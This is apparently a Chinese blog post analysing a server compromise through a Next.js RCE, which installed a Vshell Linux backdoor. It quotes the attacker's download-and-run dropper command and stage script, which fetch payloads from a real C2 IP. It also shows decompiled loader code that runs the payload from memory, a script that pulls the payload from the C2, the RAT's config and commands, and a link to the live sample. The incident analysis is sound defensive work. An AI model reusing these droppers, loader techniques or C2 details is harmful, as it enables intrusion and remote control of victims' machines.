---
title: "记服务器因CVE-2025-66478,CVE-2025-55182被挂C2的逆向分析经历"
published: 2025-12-06T15:53:00.000Z
updated: 2026-12-05T04:46:45.000Z
description: "本文从一次 Umami/Next.js RCE 入侵事件出发，分析投递脚本、内存加载器和 Golang C2 Payload 的配置、通信与远程控制能力。"
image: ""
tags: ["网络安全", "逆向", "CVE", "RCE", "Vshell"]
category: "运维"
categories: ["运维", "网络安全"]
draft: false
lang: "zh_CN"
---

# 背景
周六傍晚休息的时候阿里云突然给打电话，说服务器可能受到黑客入侵。上阿里云控制台看了一眼：
![1.png](./images/2025/12/1385012706.png)

担心的事情还是发生了。阿里云告警和容器日志都指向运行 Umami 的镜像，里面执行了一个远程 Shell 脚本。结合刚披露的 Next.js RCE 漏洞，判断入口大概率为 `CVE-2025-55182` / `CVE-2025-66478` 相关的 RCE。

~~作为一个CTFer，这送上门的样本不研究一下说不过去吧（~~

# 分析
## 脚本
阿里云给出的警告可以看到执行shell脚本：
```shell
/bin/sh -c wget https://sup001.oss-cn-hongkong.aliyuncs.com/123/python1.sh && chmod 777 python1.sh && ./python1.sh
```
尝试手动下载下来那个`python1.sh`：
```shell
export PATH=$PATH:/bin:/usr/bin:/sbin:/usr/local/bin:/usr/sbin
mkdir -p /tmp
cd /tmp
touch /usr/local/bin/writeablex >/dev/null 2>&1 && cd /usr/local/bin/
touch /usr/libexec/writeablex >/dev/null 2>&1 && cd /usr/libexec/
touch /usr/bin/writeablex >/dev/null 2>&1 && cd /usr/bin/
rm -rf /usr/local/bin/writeablex /usr/libexec/writeablex /usr/bin/writeablex
export PATH=$PATH:$(pwd)

l64="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=l64&stage=true"
l32="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=l32&stage=true"
a64="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=a64&stage=true"
a32="119.45.243.154:8443/?h=119.45.243.154&p=8443&t=tcp&a=a32&stage=true"

v="042d0094tcp"
rm -rf $v

ARCH=$(uname -m)
if [ ${ARCH}x = "x86_64x" ]; then
    (curl -fsSL -m180 $l64 -o $v||wget -T180 -q $l64 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l64'", "'$v'")')
elif [ ${ARCH}x = "i386x" ]; then
    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l32'", "'$v'")')
elif [ ${ARCH}x = "i686x" ]; then
    (curl -fsSL -m180 $l32 -o $v||wget -T180 -q $l32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$l32'", "'$v'")')
elif [ ${ARCH}x = "aarch64x" ]; then
    (curl -fsSL -m180 $a64 -o $v||wget -T180 -q $a64 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$a64'", "'$v'")')
elif [ ${ARCH}x = "armv7lx" ]; then
    (curl -fsSL -m180 $a32 -o $v||wget -T180 -q $a32 -O $v||python -c 'import urllib;urllib.urlretrieve("http://'$a32'", "'$v'")')
fi

chmod +x $v
(nohup $(pwd)/$v > /dev/null 2>&1 &) || (nohup ./$v > /dev/null 2>&1 &) || (nohup /usr/bin/$v > /dev/null 2>&1 &) || (nohup /usr/libexec/$v > /dev/null 2>&1 &) || (nohup /usr/local/bin/$v > /dev/null 2>&1 &) || (nohup /tmp/$v > /dev/null 2>&1 &)
#
```
发现是根据CPU架构下载对应版本的ELF文件。

## 加载器
尝试手动下载上面脚本中的amd64架构的二进制，并通过IDA Pro打开：
![2.png](./images/2025/12/2312469940.png)

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  struct hostent *v3; // rax
  in_addr_t v4; // eax
  int v5; // eax
  int v6; // ebx
  int v7; // r12d
  int v8; // edx
  _BYTE *v9; // rax
  __int64 v10; // rcx
  _DWORD *v11; // rdi
  _BYTE buf[2]; // [rsp+2h] [rbp-1476h] BYREF
  int optval; // [rsp+4h] [rbp-1474h] BYREF
  char *argva[2]; // [rsp+8h] [rbp-1470h] BYREF
  sockaddr addr; // [rsp+1Ch] [rbp-145Ch] BYREF
  char name[33]; // [rsp+2Fh] [rbp-1449h] BYREF
  char resolved[1024]; // [rsp+50h] [rbp-1428h] BYREF
  _BYTE v19[4136]; // [rsp+450h] [rbp-1028h] BYREF

  if ( !access("/tmp/log_de.log", 0) )
    exit(0);
  qmemcpy(name, "119.45.243.154", sizeof(name));
  *(_QWORD *)&addr.sa_family = 4213178370LL;
  *(_QWORD *)&addr.sa_data[6] = 0LL;
  v3 = gethostbyname(name);
  if ( v3 )
    v4 = **(_DWORD **)v3->h_addr_list;
  else
    v4 = inet_addr(name);
  *(_DWORD *)&addr.sa_data[2] = v4;
  v5 = socket(2, 1, 0);
  v6 = v5;
  if ( v5 >= 0 )
  {
    optval = 10;
    setsockopt(v5, 6, 7, &optval, 4u);
    while ( connect(v6, &addr, 0x10u) == -1 )
      sleep(0xAu);
    send(v6, "l64   ", 6uLL, 0);
    buf[0] = addr.sa_data[0];
    buf[1] = addr.sa_data[1];
    send(v6, buf, 2uLL, 0);
    send(v6, name, 0x20uLL, 0);
    v7 = syscall(319LL, "a", 0LL);
    if ( v7 >= 0 )
    {
      while ( 1 )
      {
        v8 = recv(v6, v19, 0x1000uLL, 0);
        if ( v8 <= 0 )
          break;
        v9 = v19;
        do
          *v9++ ^= 0x99u;
        while ( (int)((_DWORD)v9 - (unsigned int)v19) < v8 );
        write(v7, v19, v8);
      }
      v10 = 1024LL;
      v11 = v19;
      while ( v10 )
      {
        *v11++ = 0;
        --v10;
      }
      close(v6);
      realpath(*argv, resolved);
      setenv("CWD", resolved, 1);
      argva[0] = "[kworker/0:2]";
      argva[1] = 0LL;
      fexecve(v7, argva, _bss_start);
    }
  }
  return 0;
}
```
加载器的主流程分为四步：
1. `v7 = syscall(319LL, "a", 0LL);`，`319` 是 Linux x86-64 上的 `memfd_create` 系统调用。加载器把收到的 Go Payload 写进名为 `a` 的匿名内存文件，随后直接执行，因此真正的 Payload 在磁盘上找不到；
2. `*v9++ ^= 0x99u;` 对下载数据逐字节异或 `0x99`。这应该主要用于规避简单的明文 ELF 特征检测或者绕过防火墙之类的；
3. `argva[0] = "[kworker/0:2]";` 把用户态进程的 `argv[0]` 伪装成内核工作线程名；
4. `setenv("CWD", resolved, 1);` 保留了加载器的真实路径，后续自删除等逻辑会用到这个环境变量。

程序启动后先检测 `/tmp/log_de.log`，文件存在便直接退出。连接失败时每 10 秒重试；连接成功后进入 `recv -> XOR -> write(memfd)` 循环，直到 C2 关闭连接，再通过 `fexecve` 执行内存中的 Payload。

从上述逆向代码可很明显的看出发马的服务器IP为`119.45.243.154`，但是端口没找到。分析一下设置端口部分的代码：
```c
*(_QWORD *)&addr.sa_family = 4213178370LL;
```
其中，`4213178370LL`(DEC)=`0xFB200002`(HEX)，因为是QWORD，即64位值，所以实际值为`0x00000000FB200002`。同时因为是小端序，所以实际存储在内存的offset中的格式是`02 00 20 FB 00 00 00 00`。  
`sockaddr`在内存中的offset一般是：
* offset 0–1：sa_family（2 字节）
* offset 2–15：sa_data（14 字节）

也就是说，上述赋值语句实现了：
1. offset 0: `sa_family`的低字节=`0x02`
2. offset 1: `sa_family`的高字节=`0x00`
3. offset 2: `sa_data[0]`=`0x20`
4. offset 3: `sa_data[1]`=`0xFB`
5. offset 4..7: `sa_data[2..5]`=`0x00 0x00 0x00 0x00`
其中，`sa_data[0..1]`代表了端口，`sa_data[2..5]`代表IP。因为网络字节序为大端序，因此实际端口就是`0x20FB`，即`8443`。后面也可找到赋值IP的部分：
```c  
v3 = gethostbyname(name);
if ( v3 )
  v4 = **(_DWORD **)v3->h_addr_list;
else
  v4 = inet_addr(name);
*(_DWORD *)&addr.sa_data[2] = v4;
```

编写一个Python脚本，按照这个加载器中的逻辑连接服务器并尝试加载Payload到ELF文件：
```python
import socket
import time
import os

C2_HOST = "119.45.243.154"
C2_PORT = 8443

OUTPUT_FILE = "payload.elf"

def xor_decode(data):
    return bytes([b ^ 0x99 for b in data])

def main():
    # 删除旧的文件
    if os.path.exists(OUTPUT_FILE):
        os.remove(OUTPUT_FILE)

    while True:
        try:
            print(f"[+] Connecting to C2 {C2_HOST}:{C2_PORT} ...")
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_HOST, C2_PORT))
            print("[+] Connected.")

            # Handshake
            s.send(b"l64   ")
            s.send(b"\x20\xfb")  # fake port
            s.send(b"119.45.243.154".ljust(32, b"\x00"))

            print("[+] Handshake sent.")
            print(f"[+] Writing decrypted ELF data to {OUTPUT_FILE}\n")

            with open(OUTPUT_FILE, "ab") as f:
                while True:
                    data = s.recv(4096)
                    if not data:
                        print("[-] C2 closed connection.")
                        break

                    decrypted = xor_decode(data)
                    f.write(decrypted)

                    print(f"[+] Received {len(data)} bytes, written to file.")

            print("[*] Reconnecting in 10 seconds...\n")
            time.sleep(10)

        except Exception as e:
            print(f"[-] Error: {e}")
            print("[*] Reconnecting in 10 seconds...\n")
            time.sleep(10)

if __name__ == "__main__":
    main()
```
运行可得到一个ELF文件`payload.elf`。

## Payload.elf
先丢到微步云沙箱里检测一下，发现确实是个木马：
![3.png](./images/2025/12/1828954068.png)

但是沙箱并未检测出一些高危行为。问了一下Reverse方向的学长，把样本发给对方研究了一下发现是Golang编写的。使用GoReSym导出符号表，并加载进IDA Pro：
```cmd
\GoReSym.exe payload.elf > symbols.json
```
让AI编写一个IDA Pro的脚本导入符号表：
```python
import json
import idc
import idaapi
import idautils

# ⚠️ 修改这里：指向你刚才生成的 symbols.json 文件路径
json_path = r"D:\\Desktop\\symbols.json" 

def restore_symbols():
    print("[-] Loading symbols from JSON...")
    try:
        with open(json_path, 'r', encoding='utf-8') as f:
            data = json.load(f)
    except Exception as e:
        print(f"[!] Error opening file: {e}")
        return

    # 1. 恢复用户函数 (UserFunctions)
    count = 0
    for func in data.get('UserFunctions', []):
        start_addr = func['Start']
        # 你的 JSON 里全是混淆名字，比如 shK3zqV.O86rtPRpp
        # 我们主要关心完整的 FullName
        full_name = func['FullName']
        
        # 清理名称中 IDA 不喜欢的字符
        safe_name = full_name.replace("(", "_").replace(")", "_").replace("*", "ptr_").replace("/", "_")
        
        # 尝试重命名
        if idc.set_name(start_addr, safe_name, idc.SN_NOWARN | idc.SN_NOCHECK) == 1:
            # 可选：如果重命名成功，尝试让 IDA 重新分析该处为代码
            idc.create_insn(start_addr)
            idc.add_func(start_addr)
            count += 1
            
    print(f"[+] Successfully renamed {count} functions.")

if __name__ == "__main__":
    restore_symbols()
```

在 IDA 中通过 `File` → `Script file` 选择上述脚本即可导入符号表。经过核对，这个 ELF 是静态链接、去掉 ELF 符号表但保留 Go `pclntab` 的 Go 程序，样本 SHA-256 为：

```text
4b08bfa1aaa1ed30ce6702cb05eb005b5559aa885fb05e551be759201b6fc0bb
```

GoReSym 只恢复了部分函数名，完整的 `pclntab` 大约包含 9626 个函数。包名和函数名明显经过类似 `garble` 的混淆，但 Go 类型字段、字符串和调用关系仍足够还原主要行为。

接下来是让 AI 逆向的结果：

### 程序身份

Go Payload 的握手会发送完整版本串 `4.9.3`，核心协议版本为 `4.9`。配置字段、命令名称、版本校验和通信方式都与 **Vshell 4.9.3 系列 Linux Agent** 吻合。

### 内嵌配置

Agent 的 C2 配置不是明文。程序在虚拟地址 `0x8c6339` 附近保留约 20 KiB 的配置块，前 16 字节同时作为 AES key 和 IV，其余部分使用 AES-128-CBC 解密，并采用 NUL 填充。解出的实际配置为：

```json
{
  "server": "119.45.243.154:8443",
  "type": "tcp",
  "vkey": "qwe123qwe123",
  "proxy": "",
  "salt": "qwe123qwe123",
  "l": false,
  "e": false,
  "d": 30,
  "h": 10
}
```

结合 Go 类型中的残留字段名，可以确认：

* `type: "tcp"`：当前为 TCP 反向连接模式。
* `proxy: ""`：没有配置出站代理，属于直连 C2。
* `h: 10`：约为 10 秒心跳。
* `d: 30`：约为 30 秒断线/连接超时。
* `l: false`：没有启用监听模式。
* `e: false`：对应 `Ebpf` 字段，但没有发现 eBPF 实现被启用。
* vkey 和 salt 都是弱默认值，进一步说明它很可能来自公开流传的破解版或批量生成版本。

### 依赖包映射

符号表中的包名与程序控制流可以对应到以下组件：

| 混淆包名 | 实际依赖 | 能说明什么 |
| :--- | :--- | :--- |
| `ojQuzc_T` | Aliyun OSS Go SDK | 支持 OSS 上传、下载和对象存储中转 |
| `l2FdnE6` | `os/exec` | 能创建进程、执行系统命令 |
| `qzjJr5PCHfoj` | `os` / 文件系统 | 目录遍历、文件读写、权限和时间修改 |
| `PqV1YDIP` | `godbus/dbus` | 用于调用桌面门户的截屏接口 |
| `r_zJbsaQ` | `net` | TCP/UDP 连接、监听和转发 |
| `J9ItGl7U` | `net/http` 及其 HTTP/2 实现 | 提供 HTTP 栈，并作为 OSS SDK 的依赖 |
| `c376cVel0vv` | `math/rand` | Go 标准随机数库 |
| `Otkxde` | `crypto/elliptic` | TLS、证书和标准公钥运算依赖 |
| `R9HKQ1C6` | `kardianos/service` | 支持 systemd、Upstart、OpenRC、SysV 等服务安装 |

### 远程控制能力

命令分派函数位于 `UXTgUQ_stlzy_RraJUM`。它根据命令字符串长度和内容跳转到不同处理函数：

| 命令 | 实际功能 |
| :--- | :--- |
| `A` / `B` | 获取当前目录、系统和文件列表 |
| `C` / `F` / `U` | 读取或流式读取文件 |
| `D` / `Upload` | 写入本地文件，即从 C2 上传到受害主机 |
| `Download` | 打开本地文件、Seek 后回传给 C2，即从受害主机下载 |
| `E` | 删除文件或目录 |
| `H` | 复制文件 |
| `I` | 重命名或移动 |
| `J` | 创建目录 |
| `K` | 修改文件时间戳 |
| `M` | 执行 `/bin/sh -c <命令>` 并回传输出 |
| `S` | 截屏，结果编码为 JPEG 后回传 |
| `VI` / `VR` | 安装或卸载系统服务 |
| `OSS` | 初始化阿里云 OSS 客户端和 Bucket |
| `DSELF` | 自动删除当前样本 |
| `EXIT` | 结束当前会话控制逻辑 |
| `LocalRun` | 本地进程/命令执行分支 |
| `InjectRun` | 高级执行分支；静态调用图中包含参数解析和后续调度 |
| `PluginRun` | 插件执行，代码包含 `/proc/%d/fd/%d`、`LD_PRELOAD`、`LD_PARAMS` |

交互式终端模块会分配 PTY，优先尝试 `/bin/zsh`、`/bin/bash`、`/bin/busybox` 和 `/bin/sh`，并设置：

```shell
TERM=xterm
HISTFILE=/tmp/.del
```

文件管理中的内联读写有约 30 MiB 的上限，更大的文件走 `Upload`/`Download` 的流式通道。

### 截屏与插件加载

截屏通过桌面门户完成。程序会调用：

```text
org.freedesktop.portal.Desktop
org.freedesktop.portal.Screenshot.Screenshot
```

并通过 X11 路径做补充实现。`PqV1YDIP` 在这里对应桌面门户截屏流程。

`PluginRun` 会构造 `/proc/<pid>/fd/<fd>`，写入内容并设置 `LD_PRELOAD` 和 `LD_PARAMS`，随后通过动态链接器加载插件。这段控制流对应动态库式插件能力。

### 通信与传输

当前配置为原始 TCP 反向连接，程序使用自定义长度分帧、版本校验和 vkey 认证。主动 TCP 路径未经过额外的 TLS 包装。程序同时链接了 HTTP、HTTP/2、TLS 和 SOCKS5 组件，它们用于实现其他传输与代理模式；当前实例的 C2 配置仍然选择 TCP。

特殊分支的静态含义如下：

* `Z` 返回静态字符串 `mysql_close\t1`，调用图中没有对应的数据库连接或扫描模块。
* OSS SDK 提供上传、下载和对象存储中转实现；实际调用记录需要结合 OSS 访问日志和云审计确认。
* `InjectRun` 对应高级执行分支，静态调用图中包含整数解析和后续执行调度。
* `crypto/elliptic`、大整数和随机数库属于 Go TLS、证书和标准密码栈依赖。
* Payload 的独立模块包含终端、文件、截屏、服务和插件功能。
* `119.45.243.154` 是配置中的 C2/Teamserver 地址，更可能是攻击者控制的 VPS、中转节点或 C2 入口。

命令分派器的位置在 `0x7cc5c0`：

![4.png](./images/2025/12/3232390812.png)

入口先校验消息结构和会话状态，随后根据命令字符串长度进入不同分支。沿调用链继续追踪可以看到：`J` 调用 `os.MkdirAll`，用于创建目录；`H` 进入文件复制流程；`I` 调用重命名；`E` 删除目标文件或目录。

`Z` 分支返回静态字符串 `mysql_close\t1`。调用图中对应的是纯字符串响应，当前按占位分支处理。

### 还原后的攻击链

1. 攻击者利用 Umami 容器中的 Next.js RCE 执行初始化 Shell。
2. Shell 从 `sup001.oss-cn-hongkong.aliyuncs.com` 下载 `python1.sh`。
3. 脚本按 `uname -m` 从 C2 下载对应架构的 stage。
4. C 加载器连接 `119.45.243.154:8443`，接收 XOR `0x99` 编码的 Go Payload，写入 memfd 后直接执行。
5. Go Agent 解密内嵌配置，以 TCP 连接 C2，通过 vkey 完成会话认证。
6. 操作者可以下发终端、文件管理、截屏、服务持久化、代理或插件相关命令。

加载器本身负责单例检查、下载和内存执行；系统服务安装由 Go Agent 的 `VI` 命令触发。

# 总结
AI给出的最终画像是：

> 一个经过混淆的 Vshell 4.9.3 系列 Linux Agent，具备交互式 PTY、命令执行、文件管理与传输、截屏、服务安装/卸载、自删除、代理以及 `LD_PRELOAD` 插件加载能力。当前配置为 TCP 直连 `119.45.243.154:8443`，心跳约 10 秒、断线阈值约 30 秒，vkey 和 salt 均为弱默认值。没有充分证据表明它内置了 MySQL 爆破、挖矿、DDoS 或勒索模块。

对于我们个人自建服务来说，爆出高风险 CVE 时，最稳妥的处理是先停用对应入口，完成升级和凭据轮换后再恢复；如果已经执行过未知样本，也许可以先保留内存、进程和环境证据（_丢给AI分析_），再清理容器、服务器等，必要的时候建议重装。

----
样本下载：
* [Payload.zip](https://drive.iyoroy.cn/Misc/%E8%AE%B0%E4%B8%80%E6%AC%A1%E6%9C%8D%E5%8A%A1%E5%99%A8%E8%A2%AB%E6%8C%82RCE%E7%9A%84%E9%80%86%E5%90%91%E5%88%86%E6%9E%90%E7%BB%8F%E5%8E%86/Payload.zip)

__注：此样本未经任何处理，请勿在不加安全措施的情况下直接运行！__
密码`20251206`
